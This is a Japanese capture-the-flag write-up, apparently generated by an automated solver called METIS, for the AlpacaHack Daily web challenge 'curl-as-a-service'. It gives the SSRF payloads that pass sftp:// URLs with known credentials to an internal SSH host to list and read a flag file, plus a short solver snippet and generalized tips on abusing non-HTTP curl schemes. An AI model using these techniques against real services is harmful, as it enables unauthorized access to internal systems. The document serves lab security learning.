# curl as a service

| 項目 | 内容 |
| --- | --- |
| 大会 | AlpacaHack Daily |
| 問題番号 | curl-as-a-service |
| カテゴリ | web |
| 配点 | 5 |
| 状態 | 解決済み（公式判定で正解: 2026-11-23 10:01 JST） |
| Flag | `⟦answer:alpacahack-daily/curl-as-a-service.md#flag⟧` |
| Flag照合 | 公式判定で正解した文字列と一致 |
| タグ | web, ssrf, curl, sftp, internal-service |
| 問題URL | https://alpacahack.com/daily/challenges/curl-as-a-service |
| METIS run | `f77720d9a4e7414f9925d80338e88b51` |

## 概要

フロントエンドの /curl がユーザ指定 URL をそのまま curl に渡す SSRF。内部ホスト secret で sshd が動いており、Dockerfile に記載の認証情報で sftp:// を使いルートディレクトリを列挙、ランダム名の flag ファイルを読み出した。

## 解析

/curl は url パラメータを curl に渡して出力を JSON で返す。プロトコル制限がなく http 以外も使える。内部ホスト secret は sshd を alpaca:hack で公開し、flag は /flag-<md5>.txt に置かれる。curl に --insecure が付いているため SFTP のホスト鍵検証もスキップされる。

## 解法

1. POST /curl url=sftp://alpaca:hack@secret/ でディレクトリ一覧を取得し flag-<md5>.txt を見つける。
2. POST /curl url=sftp://alpaca:hack@secret/flag-<md5>.txt で内容を読む。

```python
ls = run("sftp://alpaca:hack@secret/")
m = re.search(r"flag-[0-9a-f]{32}\.txt", ls)
print(run("sftp://alpaca:hack@secret/" + m.group(0)))
```

## 使用したスクリプト

- [curl-as-a-service-solver.py](files/curl-as-a-se/curl-as-a-service-solver.py)

## 学び・再利用できる手法

- curl 系 SSRF では http 以外のスキーム（sftp/scp/file/gopher 等）を検討する。
- sftp:// のディレクトリ URL は一覧を返すので未知ファイル名の探索に使える。

- **curl SSRF で sftp:// を使い内部 SSH サーバのファイルを読む**（web）: URL を curl に渡すサービスで sftp://user:pass@host/ を指定し、内部 sshd のディレクトリ一覧とファイル内容を取得する。末尾スラッシュ付き URL で一覧が得られる。
  - 適用条件: curl がユーザ指定 URL を制限なく処理し、libssh2 等で SFTP 対応ビルドであること。内部 SSH の認証情報が判明し、ホスト鍵検証が無効（--insecure 等）か通ること。

## METISの記録

- 期間: 2026-11-23 09:21 JST 〜 2026-11-23 10:01 JST
- 使用アクション数: 11（official_flag_submission_browser ×1, read_only_artifact_analysis ×7, scoped_web_requests ×3）
- 判定方式: official_browser_observed

### 提出履歴

| 時刻 | 判定 | 回数 |
| --- | --- | --- |
| 2026-11-23 10:01 JST | correct | 1 |

### 配布ファイル・取得データ

| ファイル | サイズ | SHA-256 |
| --- | --- | --- |
| 00-problem.html | 389,378 | `277e56d3d93280894e213fae99d1296a0c54d8a800f6fec9b52a4e6dc655fe82` |
| 01-00-curl-as-a-service.tar.gz | 1,880 | `166e8e03ec26097a41cc69d336c5a205bd2977e0dbcce9ab187d84ef6594244d` |
| .metis-derived/afa7a8c01a8443f6a7f111238fc23553.bin | 20,480 | `81b2aa579b3cc729a721a4c46b950fbd09c87c12df2a89bed70b5b6cbf2fc383` |
| .metis-web/fd994aa2133946e9a828c8472f9be1de.bin | 1,515 | `f0934444c5af656625ab39c7244e2501047c60837c8e5d910472e41b1bb17998` |
| .metis-web/4bae13f7d3b84109ac3b3d5f001591b8.bin | 1,515 | `f0934444c5af656625ab39c7244e2501047c60837c8e5d910472e41b1bb17998` |
| .metis-web/0c4b201a7bfa466e848aa21c5306e98a.bin | 88 | `42d0eb7c5460bc7fc8cbd4a523ec9fe61a807e55118e236aa5e7e4f918fd3ffd` |

<sub>METIS writeup — 更新: 2026-11-23 18:33 JST</sub>
